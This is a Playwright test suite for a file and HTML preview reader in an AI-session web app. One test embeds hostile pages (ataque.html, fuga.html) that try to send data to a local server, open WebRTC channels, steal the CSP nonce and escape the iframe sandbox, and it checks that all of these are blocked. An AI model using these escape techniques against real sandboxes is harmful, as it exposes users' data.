import { createHash } from 'node:crypto'
import { createSocket } from 'node:dgram'
import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { RUNNER } from '../src/conversation/htmlPreview'
import { expect, openSeededSession, test } from './fixtures'

const png = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+aWQ0AAAAASUVORK5CYII=', 'base64')

test('abre arquivos de diferentes formatos no scratchpad da conversa', async ({ page, context }) => {
  const files = {
    'clonar_agendas.sql': 'BEGIN;\nSELECT 1;\nCOMMIT;\n',
    'reservas.py': 'print("reservas")\n',
    'regras.versão-123': 'limite = 7\n',
    'agenda.PNG': png,
    'mapa.svg': '<svg xmlns="http://www.w3.org/2000/svg" width="20" height="20"><title>Mapa da loja</title><rect width="20" height="20"/><script>document.querySelector("title").remove()</script></svg>',
    'dados.123': Buffer.from([0, 1, 255]),
  }
  const expectedRoutes = new Map<string, string | Buffer>()
  await context.route('**/api/sessions/*/scratchpad/*', (route) => {
    const body = expectedRoutes.get(new URL(route.request().url()).pathname)
    expect(body).toBeDefined()
    expect(route.request().headers()['x-maestro']).toBe('1')
    return route.fulfill({ contentType: 'application/octet-stream', body })
  })
  await page.route(/\/api\/sessions\/[0-9a-f-]+$/, async (route) => {
    const response = await route.fetch()
    const snapshot = await response.json()
    const paths: string[] = []
    for (const [name, body] of Object.entries(files)) {
      const path = `/tmp/claude-1000/-home-vi-dev-loja/${snapshot.session_id}/scratchpad/${name}`
      const key = createHash('sha256').update(path).digest('hex')
      expectedRoutes.set(`/api/sessions/${snapshot.session_id}/scratchpad/${key}`, body)
      paths.push(path)
    }
    snapshot.items.push({
      type: 'text', id: 'scratchpad-reply', parent_tool_use_id: null,
      text: paths.map((path) => `\`${path}\``).join('\n\n'), streaming: false,
    })
    await route.fulfill({ response, json: snapshot })
  })
  await openSeededSession(page)
  for (const name of Object.keys(files) as (keyof typeof files)[]) {
    const opened = page.waitForEvent('popup')
    await page.getByRole('link').filter({ hasText: `/scratchpad/${name}` }).click()
    const preview = await opened
    await expect(preview.getByRole('heading', { name })).toBeVisible()
    const download = preview.getByRole('link', { name: 'Baixar arquivo' })
    await expect(download).toHaveAttribute('download', name)
    if (name === 'agenda.PNG') {
      const image = preview.getByRole('img', { name })
      await expect.poll(() => image.evaluate((node: HTMLImageElement) => node.naturalWidth)).toBe(1)
    } else if (name === 'mapa.svg') {
      const frame = preview.locator('iframe')
      await expect(frame).toHaveAttribute('sandbox', 'allow-popups allow-popups-to-escape-sandbox')
      await expect(frame.contentFrame().locator('svg')).toBeVisible()
      await expect(frame.contentFrame().locator('svg title')).toHaveText('Mapa da loja')
    } else if (name === 'dados.123') {
      await expect(preview.getByRole('status')).toHaveText('Arquivo disponível para baixar.')
      const downloading = preview.waitForEvent('download')
      await download.click()
      expect((await downloading).suggestedFilename()).toBe(name)
    } else {
      await expect(preview.locator('pre')).toHaveText(files[name])
    }
    await preview.close()
  }
})

test('abre uma prévia HTML da conversa em uma aba isolada do Maestro', async ({ page, context }) => {
  const name = 'Prévia A.html'
  const folder = 'propostas'
  const key = [folder, name].map((part) => createHash('sha256').update(part).digest('hex')).join('.')
  const image = 'Prévia A.png'
  const imageKey = createHash('sha256').update(image).digest('hex')
  const label = 'Ver comparação no navegador'
  await page.route(/\/api\/sessions\/[0-9a-f-]+$/, async (route) => {
    const response = await route.fetch()
    const snapshot = await response.json()
    const reference = JSON.stringify({ path: `/mnt/data/${folder}/${name}`, title: label })
    snapshot.items.push({
      type: 'text', id: 'artifact-reply', parent_tool_use_id: null, text: `![Miniatura da comparação](sandbox:/mnt/data/Pr%C3%A9via%20A.png)\n\nvisualize${reference}`, streaming: false,
    })
    await route.fulfill({ response, json: snapshot })
  })
  await context.route(`**/api/artifacts/${key}`, (route) => {
    expect(route.request().headers()['x-maestro']).toBe('1')
    return route.fulfill({
      contentType: 'application/octet-stream',
      body: '<!doctype html><h1>Veja as três opções</h1><noscript><details><summary>Fila por prioridade</summary><p>Nove conversas visíveis.</p></details></noscript><script>document.body.textContent = "Script executado"</script>',
    })
  })
  await context.route(`**/api/artifacts/${imageKey}`, (route) => route.fulfill({
    contentType: 'application/octet-stream',
    body: png,
  }))
  await openSeededSession(page)
  const inline = page.getByRole('img', { name: 'Miniatura da comparação' })
  await expect(inline).toHaveAttribute('src', /^blob:/)
  await expect.poll(() => inline.evaluate((node: HTMLImageElement) => node.naturalWidth)).toBe(1)
  const imageOpened = page.waitForEvent('popup')
  await page.getByRole('link', { name: 'Miniatura da comparação' }).click()
  const imagePreview = await imageOpened
  const fullSize = imagePreview.getByRole('img', { name: image })
  await expect.poll(() => fullSize.evaluate((node: HTMLImageElement) => node.naturalWidth)).toBe(1)

  const opened = page.waitForEvent('popup')
  await page.getByRole('link', { name: label }).click()
  const preview = await opened
  const frame = preview.locator('iframe')
  await expect(frame).toHaveAttribute('sandbox', 'allow-popups allow-popups-to-escape-sandbox')
  await expect(frame.contentFrame().getByRole('heading', { name: 'Veja as três opções' })).toBeVisible()
  const fallback = frame.contentFrame().locator('noscript details')
  await fallback.locator('summary').click()
  await expect(fallback.locator('p')).toHaveText('Nove conversas visíveis.')
  await expect(fallback.locator('p')).toBeVisible()
  await expect(preview.getByRole('link', { name: 'Baixar arquivo' })).toHaveAttribute('download', name)
})

test('a prévia HTML mostra as imagens e os estilos da pasta e abre os links em outra aba', async ({ page, context }) => {
  const folder = '/projetos/loja/.runtime/redesenho'
  const files: Record<string, string | Buffer> = {
    [`${folder}/index.html`]: `<!doctype html><link rel="stylesheet" href="css/pagina.css">
      <nav><a href="#fim">Ir para o fim</a></nav><h1>Telas novas</h1>
      <a href="depois/m%C3%AAs.png" target="_blank"><img loading="lazy" src="depois/m%C3%AAs.png" alt="Mês" width="60" height="60"></a>
      <a href="outra.html#topo">Outra página</a>
      <div style="height: 3000px"></div><h2 id="fim">Fim da página</h2>`,
    [`${folder}/outra.html`]: '<!doctype html><h1>Segunda página</h1><img src="../redesenho/depois/mês.png" alt="Mês de novo">',
    [`${folder}/css/pagina.css`]: 'h1 { color: rgb(1, 2, 3); background-image: url("../depois/mês.png") }',
    [`${folder}/depois/mês.png`]: png,
  }
  await context.route('**/api/sessions/*/arquivo?*', (route) => {
    expect(route.request().headers()['x-maestro']).toBe('1')
    const body = files[new URL(route.request().url()).searchParams.get('path') ?? '']
    return body === undefined
      ? route.fulfill({ status: 404, json: { detail: 'Arquivo indisponível nesta máquina.' } })
      : route.fulfill({ contentType: 'application/octet-stream', body })
  })
  const width = (image: import('@playwright/test').Locator) => image.evaluate((node: HTMLImageElement) => node.naturalWidth)
  const session = await openSeededSession(page)
  // A tab of its own: Playwright's clicks inside the scriptless frame log errors the page did not cause.
  const reader = await context.newPage()
  await reader.goto(`/sessions/${session}/arquivo?caminho=${encodeURIComponent(`${folder}/index.html`)}`)
  const frame = reader.locator('iframe').contentFrame()
  const heading = frame.getByRole('heading', { name: 'Telas novas' })
  await expect(heading).toBeVisible()
  await expect.poll(() => width(frame.getByRole('img', { name: 'Mês' }))).toBe(1)
  await expect(heading).toHaveCSS('color', 'rgb(1, 2, 3)')
  await expect(heading).toHaveCSS('background-image', /^url\("data:image\/png/)

  const imageOpened = reader.waitForEvent('popup')
  await frame.getByRole('link', { name: 'Mês' }).click()
  const image = await imageOpened
  await expect.poll(() => width(image.getByRole('img', { name: 'mês.png' }))).toBe(1)

  const pageOpened = reader.waitForEvent('popup')
  await frame.getByRole('link', { name: 'Outra página' }).click()
  const other = (await pageOpened).locator('iframe').contentFrame()
  await expect(other.getByRole('heading', { name: 'Segunda página' })).toBeVisible()
  await expect.poll(() => width(other.getByRole('img', { name: 'Mês de novo' }))).toBe(1)

  await frame.getByRole('link', { name: 'Ir para o fim' }).click()
  await expect(frame.getByRole('heading', { name: 'Fim da página' })).toBeInViewport()
  await expect(heading).toBeAttached()
})

test.describe('leitor de arquivos da conversa', () => {
  type Files = Record<string, string | Buffer>
  const root = '/projetos/loja'

  async function serve(context: import('@playwright/test').BrowserContext, files: Files, locations: Record<string, object> = {}) {
    await context.route('**/api/sessions/*/arquivo?*', (route) => {
      const body = files[new URL(route.request().url()).searchParams.get('path') ?? '']
      return body === undefined
        ? route.fulfill({ status: 404, json: { detail: 'Arquivo indisponível nesta máquina.' } })
        : route.fulfill({ contentType: 'application/octet-stream', body })
    })
    await context.route('**/api/sessions/*/locate?*', (route) => route.fulfill({
      json: { kind: 'missing', path: null, entries: [], candidates: [], total: 0, ...locations[new URL(route.request().url()).searchParams.get('path') ?? ''] },
    }))
  }
  // A tab of its own: the requests that fail on purpose and the blocked scripts log errors in the console.
  async function openFile(page: import('@playwright/test').Page, context: import('@playwright/test').BrowserContext, path: string) {
    const session = await openSeededSession(page)
    const reader = await context.newPage()
    await reader.goto(`/sessions/${session}/arquivo?caminho=${encodeURIComponent(path)}&linha=2`)
    return reader
  }
  const entry = (relative: string, type = 'file') => ({ path: `${root}/${relative}`, relative, type })

  test('acha o arquivo de um caminho incompleto e deixa escolher quando há vários', async ({ page, context }) => {
    await serve(context, { [`${root}/web/backend/api.py`]: 'import os\nprint(os)\n', [`${root}/b/models.py`]: 'modelo b\nfim' }, {
      'backend/api.py': { candidates: [entry('web/backend/api.py')], total: 1 },
      'models.py': { candidates: [entry('a/models.py'), entry('b/models.py')], total: 2 },
    })
    const reader = await openFile(page, context, 'backend/api.py')
    await expect(reader.locator('pre')).toContainText('import os')
    await expect(reader.locator('mark')).toHaveText('print(os)')
    await expect(reader.locator('[data-test="file-path"]')).toHaveText(`${root}/web/backend/api.py`)

    const choice = await openFile(page, context, 'models.py')
    await expect(choice.getByRole('heading', { name: 'Há 2 arquivos' })).toBeVisible()
    await choice.getByRole('link', { name: 'b/models.py' }).click()
    await expect(choice.locator('pre')).toContainText('modelo b')
    await choice.goBack()
    await expect(choice.getByRole('link', { name: 'a/models.py' })).toBeVisible()
  })

  test('mostra a pasta e explica o que não pode abrir', async ({ page, context }) => {
    await serve(context, { [`${root}/docs/a.txt`]: 'conteúdo' }, {
      'docs/': { kind: 'directory', path: `${root}/docs`, entries: [entry('docs/sub', 'directory'), { ...entry('docs/a.txt'), relative: 'a.txt' }], total: 2 },
      '/etc/hosts': { kind: 'outside' },
    })
    const folder = await openFile(page, context, 'docs/')
    await expect(folder.getByRole('heading', { name: 'Conteúdo da pasta' })).toBeVisible()
    await folder.getByRole('link', { name: 'a.txt' }).click()
    await expect(folder.locator('pre')).toHaveText('conteúdo')
    await expect((await openFile(page, context, '/etc/hosts')).getByRole('alert')).toContainText('fora dos projetos')
    await expect((await openFile(page, context, 'sumiu.py')).getByRole('alert')).toContainText('Não há nenhum arquivo')
  })

  test('roda os scripts da página só com o clique', async ({ page, context }) => {
    await serve(context, {
      [`${root}/index.html`]: `<!doctype html><head><script defer src="depois.js"></script><script>
          document.addEventListener('DOMContentLoaded', () => log('pronta'))
          window.addEventListener('load', () => log('carregada'))
        </script></head>
        <h1>Parado</h1><p></p><button onclick="log('clique ' + this.textContent)">fixo</button><div id="lista"></div>
        <script src="app.js"></script><script>
          localStorage.setItem('voto', '1')
          log('voto ' + localStorage.getItem('voto'))
          document.querySelector('#lista').innerHTML = '<button onclick="log(\\'clique \\' + this.textContent)">criado</button>'
        </script><script type="module">log('modulo')</script>`,
      [`${root}/app.js`]: 'function log(text) { document.querySelector("p").textContent += text + ";" }\ndocument.querySelector("h1").textContent = "Rodando"',
      [`${root}/depois.js`]: 'log("defer")',
    })
    const reader = await openFile(page, context, `${root}/index.html`)
    const frame = reader.locator('iframe').contentFrame()
    await expect(frame.getByRole('heading')).toHaveText('Parado')
    await reader.getByRole('button', { name: 'Rodar scripts' }).click()
    await expect(frame.getByRole('heading')).toHaveText('Rodando')
    await expect(frame.locator('p')).toHaveText('voto 1;defer;modulo;pronta;carregada;')
    await frame.getByRole('button', { name: 'fixo' }).click()
    await frame.getByRole('button', { name: 'criado' }).click()
    await expect(frame.locator('p')).toHaveText('voto 1;defer;modulo;pronta;carregada;clique fixo;clique criado;')
    await reader.getByRole('button', { name: 'Parar scripts' }).click()
    await expect(frame.getByRole('heading')).toHaveText('Parado')
  })

  test('os scripts da página não alcançam a rede nem o app', async ({ page, context }) => {
    // The outside world: anything that arrives here has left the page.
    const left: string[] = []
    const site = createServer((request, response) => { left.push(request.url!); response.setHeader('Access-Control-Allow-Origin', '*').end('1') })
    await new Promise<void>((ready) => site.listen(0, '127.0.0.1', ready))
    const { port } = site.address() as AddressInfo
    // WebRTC is out of the reach of the CSP: a STUN request would arrive here.
    const listener = createSocket('udp4')
    const packets: Buffer[] = []
    listener.on('message', (message) => packets.push(message))
    await new Promise<void>((ready) => listener.bind(0, '127.0.0.1', ready))
    const stun = `const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${listener.address().port}' }] })
      pc.createDataChannel('x'); pc.createOffer().then((offer) => pc.setLocalDescription(offer))`
    // The app's script is no secret either: a frame can run a copy of it, and is born without WebRTC too.
    const copy = `<script>${RUNNER}</script><script type="text/plain" data-run="">parent.postMessage('cópia: ' + typeof RTCPeerConnection, '*')</script>`
    await serve(context, {
      [`${root}/ataque.html`]: `<!doctype html><p></p><script>
        const log = (text) => { document.querySelector('p').textContent += text + ';' }
        onmessage = (event) => log(event.data)
        try { parent.document.title; log('leu o app') } catch { log('app isolado') }
        fetch('http://127.0.0.1:${port}/fuga?fetch').then(() => log('rede'), () => log('sem rede'))
        try { ${stun}; log('webrtc') } catch { log('sem webrtc') }
        // The browser hands the whole policy over in the report of a violation. With what allows a script in it,
        // a frame would start one of its own, with WebRTC back.
        const steal = (text) => {
          const [, key] = /'nonce-([^']+)'/.exec(text) ?? []
          if (!key) return log('sem chave')
          const thief = document.createElement('iframe')
          thief.srcdoc = '<script nonce="' + key + '">' + ${JSON.stringify(stun)} + ';parent.postMessage("filho rodou", "*")<' + '/script>'
          document.body.append(thief)
        }
        document.addEventListener('securitypolicyviolation', (event) => steal(event.originalPolicy), { once: true })
        new ReportingObserver(([report], observer) => { observer.disconnect(); steal(report.body.originalPolicy) }, { types: ['csp-violation'], buffered: true }).observe()
        const worker = new Worker(URL.createObjectURL(new Blob(["addEventListener('securitypolicyviolation', (event) => postMessage(event.originalPolicy)); fetch('http://127.0.0.1:${port}/fuga?worker').catch(() => {})"])))
        worker.onmessage = (event) => { worker.terminate(); steal(event.data) }
        const remote = document.createElement('script')
        remote.src = 'http://127.0.0.1:${port}/fuga?script'
        remote.onload = () => log('script da rede')
        remote.onerror = () => log('sem script da rede')
        document.body.append(remote)
        const child = document.createElement('iframe')
        child.srcdoc = '<script>parent.postMessage("filho rodou", "*");' + ${JSON.stringify(stun)} + '<' + '/script><img src=x onerror="parent.postMessage(\\'filho rodou\\', \\'*\\')">'
        document.body.append(child)
        const copy = document.createElement('iframe')
        copy.srcdoc = ${JSON.stringify(copy).replaceAll('</script', '<\\/script')}
        document.body.append(copy)
        const blank = document.createElement('iframe')
        document.body.append(blank)
        try { new blank.contentWindow.RTCPeerConnection(); log('webrtc no filho') } catch { log('filho isolado') }
        const link = document.createElement('iframe')
        link.src = 'javascript:parent.postMessage("filho rodou", "*")'
        document.body.append(link)
        setTimeout(() => log('fim'), 1500)
      </script>`,
      [`${root}/fuga.html`]: `<!doctype html><p>Fica</p><script>location.href = 'http://127.0.0.1:${port}/fuga?dados=1'</script>`,
    })
    const reader = await openFile(page, context, `${root}/ataque.html`)
    await reader.getByRole('button', { name: 'Rodar scripts' }).click()
    const result = reader.locator('iframe').contentFrame().locator('p')
    await expect(result).toContainText('fim;')
    expect((await result.textContent())!.split(';').sort()).toEqual(['', 'app isolado', 'cópia: undefined', 'filho isolado', 'fim', 'sem chave', 'sem chave', 'sem chave', 'sem rede', 'sem script da rede', 'sem webrtc'])

    const escaping = await openFile(page, context, `${root}/fuga.html`)
    await escaping.getByRole('button', { name: 'Rodar scripts' }).click()
    await expect(escaping.getByRole('button', { name: 'Parar scripts' })).toBeVisible()
    await escaping.waitForTimeout(500)
    expect(left).toEqual([])
    expect(packets).toHaveLength(0)
    listener.close()
    site.close()
  })

  test('toca áudio e mostra PDF no próprio leitor', async ({ page, context }) => {
    // One second of silence: 8 kHz, 8 bits, mono.
    const wav = Buffer.alloc(8044, 128)
    wav.write('RIFF', 0); wav.writeUInt32LE(8036, 4); wav.write('WAVEfmt ', 8); wav.writeUInt32LE(16, 16)
    wav.writeUInt16LE(1, 20); wav.writeUInt16LE(1, 22); wav.writeUInt32LE(8000, 24); wav.writeUInt32LE(8000, 28)
    wav.writeUInt16LE(1, 32); wav.writeUInt16LE(8, 34); wav.write('data', 36); wav.writeUInt32LE(8000, 40)
    await serve(context, { [`${root}/toque.wav`]: wav, [`${root}/ruim.mp4`]: Buffer.from('isto não é um vídeo'), [`${root}/guia.pdf`]: Buffer.from('%PDF-1.4\n%%EOF') })
    const audio = (await openFile(page, context, `${root}/toque.wav`)).locator('audio')
    await expect.poll(() => audio.evaluate((node: HTMLAudioElement) => node.duration)).toBe(1)
    await expect((await openFile(page, context, `${root}/ruim.mp4`)).getByRole('alert')).toContainText('não consegue reproduzir')
    await expect((await openFile(page, context, `${root}/guia.pdf`)).locator('iframe')).toHaveAttribute('src', /^blob:/)
  })
})
